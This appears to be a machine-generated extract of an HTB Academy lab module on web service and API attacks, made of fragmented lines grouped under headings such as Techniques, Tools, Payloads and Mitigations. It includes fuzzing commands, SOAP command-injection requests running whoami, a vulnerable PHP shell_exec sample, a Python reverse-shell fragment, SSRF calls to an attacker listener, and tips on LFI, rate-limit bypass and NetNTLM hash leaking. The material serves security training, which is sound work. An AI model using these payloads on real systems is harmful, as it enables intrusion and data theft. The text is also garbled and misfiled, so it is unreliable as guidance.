# HTB Academy Module: 18 Web Service & API Attacks

**Source:** 18_Web_Service_&_API_Attacks.txt
**Size:** 71506 chars

## Techniques
- Web Service Approaches/Technologies
- There are multiple approaches/technologies for providing and consuming web services:
- <methodCall>
- <methodName>examples.getStateName</methodName>
- </methodCall>
- <methodResponse>
- </methodResponse>
- The payload in XML is essentially a single <methodCall> structure. <methodCall> should
- contain a <methodName> sub-item, that is related to the method to be called. If the call
- requires parameters, then <methodCall> must contain a <params> sub-item.
- {"method": "sum", "params": {"a":3, "b":4}, "id":0}
- The {"method": "sum", "params": {"a":3, "b":4}, "id":0} object is serialized using
- JSON. Note the three properties: method, params and id. method contains the name of
- the method to invoke. params contains an array carrying the arguments to be passed. id
- by web services that informs clients of the provided services/methods, including where they
- reside and the method-calling convention.
- location, following a security through obscurity approach. In the latter case,
- directory/parameter fuzzing may reveal the location and content of a WSDL file.
- Let us start by performing basic directory fuzzing against the web service.
- SOAP web service's WSDL file. Let us perform parameter fuzzing using ffuf and the burp-
- -u 'http://<TARGET IP>:3002/wsdl?FUZZ' -fs 0 -mc 200
- :: Method : GET
- :: URL : http://<TARGET IP>:3002/wsdl?FUZZ
- :: Wordlist : FUZZ: /usr/share/seclists/Discovery/Web-
- and presented either as an entire document or as arguments to be mapped to a method
- header, we may bypass the restrictions and have the SOAP service execute a whoami
- Our whoami command was executed successfully, bypassing the restrictions through
- designs/approaches we covered. It is quite close to a normal web service, though, as it
- if ($_SERVER['REQUEST_METHOD'] === 'GET') {
- If the request method is GET, an existing function can be called with the help of

## Tools
- dirb http://<TARGET IP>:3002
- DIRB v2.22
- WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt
- curl http://<TARGET IP>:3002/wsdl
- SOAP web service's WSDL file. Let us perform parameter fuzzing using ffuf and the burp-
- ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt
- Content/burp-parameter-names.txt
- curl http://<TARGET IP>:3002/wsdl?wsdl
- curl http://<TARGET IP>:3003/ping-server.php/system/ls
- curl -X POST -d "<methodCall><methodName>wp.getUsersBlogs</methodName>
- curl -s -X POST -d "<methodCall>
- fuzzing using ffuf and the burp-parameter-names.txt list, as follows.
- ffuf -w "/home/htb-acxxxxx/Desktop/Useful Repos/SecLists/Discovery/Web-
- Content/burp-parameter-names.txt" -u 'http://<TARGET IP>:3003/?
- Repos/SecLists/Discovery/Web-Content/burp-parameter-names.txt
- Errorfile [Status: 200, Size: 19, Words: 4, Lines: 1]
- curl http://<TARGET IP>:3003/?id=1
- [{"id":"2","username":"HTB-User-John","position":"2"}]
- Local File Inclusion (LFI)
- Local File Inclusion (LFI) is an attack that affects web applications and APIs alike. It allows
- ways, one being Apache Log Poisoning. Our File Inclusion module covers LFI in detail.
- curl http://<TARGET IP>:3000/api
- perform API endpoint fuzzing using ffuf and the common-api-endpoints-mazen160.txt list, as
- curl http://<TARGET IP>:3000/api/download
- scheme. We can try mounting a Local File Inclusion (LFI) attack, though.
- curl "http://<TARGET
- curl http://<TARGET IP>:3000/api/userinfo
- curl "http://<TARGET IP>:3000/api/userinfo?id=http://<VPN/TUN Adapter IP>:
- curl "http://<TARGET IP>:3000/api/userinfo?id=<BASE64 blob>"
- curl "http://<TARGET IP>:3000/api/check-email?email=test_value"

## Payloads
- The payload in XML is essentially a single <methodCall> structure. <methodCall> should
- defines both a header structure and a payload structure. The former identifies the
- curl http://<TARGET IP>:3002/wsdl
- curl http://<TARGET IP>:3002/wsdl?wsdl
- payload = '<?xml version="1.0" encoding="utf-8"?><soap:Envelope
- print(requests.post("http://<TARGET IP>:3002/wsdl", data=payload, headers=
- header, we may bypass the restrictions and have the SOAP service execute a whoami
- Our whoami command was executed successfully, bypassing the restrictions through
- payload = f'<?xml version="1.0" encoding="utf-8"?><soap:Envelope
- print(requests.post("http://<TARGET IP>:3002/wsdl", data=payload,
- Command Injection
- Command injections are among the most critical vulnerabilities in web services. They allow
- able to inject a malicious payload to subvert the intended command and execute his own.
- Let us assess together a web service that is vulnerable to command injection.
- <?php
- "Returned:", shell_exec($cmd)));
- functions coming from user input. The shell functions include exec(), system()
- shell_exec() and the backtick operator. If the host_url's value was not escaped, the
- shell_exec() PHP function.
- server.php/system/ls. This constitutes a command injection vulnerability!
- You can test the command injection vulnerability as follows.
- curl http://<TARGET IP>:3003/ping-server.php/system/ls
- enumeration and exploitation activities, though.
- curl -X POST -d "<methodCall><methodName>wp.getUsersBlogs</methodName>
- curl -s -X POST -d "<methodCall>
- exploit the availability of the pingback.ping method against the related section's target,
- curl http://<TARGET IP>:3003/?id=1
- TIP: If there is a rate limit in place, you can always try to bypass it through headers such as
- one of the IPs from the array, it'll give a 401. A possible bypass could be setting the X-
- Information Disclosure through SQL Injection

## Methodology
- and extensibility, as well as their machine-processable descriptions thanks to the use of
- XML-RPC uses XML for encoding/decoding the remote procedure call (RPC) and
- soap:Body: (Required block) Contains the procedure, parameters, and data.
- WS-BPEL (Web Services Business Process Execution Language) - WS-BPEL web
- invoking business processes.
- Similar API specifications/protocols exist, such as Remote Procedure Call (RPC), SOAP,
- socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.
- Then, let us specify http://<VPN/TUN Adapter IP>:<LISTENER PORT> as the value of the
- Then, submit the above regex to https://jex.im/regulex/ for a visualization.
- First, we will need to append a DOCTYPE to this request.

## Mitigations
- $cmd = "ping -c" . $packets . " " . escapeshellarg($host_url);
- Two values are "parsed", packets and host_url. escapeshellarg() is used to escape the
- host_url's value. According to PHP's function reference, escapeshellarg() adds single
- quotes around a string and quotes/escapes any existing single quotes allowing you to
- argument. This function should be used to escape individual arguments to shell
- shell_exec() and the backtick operator. If the host_url's value was not escaped, the
- TIP: If there is a rate limit in place, you can always try to bypass it through headers such as
- Leaking NetNTLM hashes using UNC Paths (Windows)
- user-controlled input without properly sanitizing or safely parsing it, which may allow us to

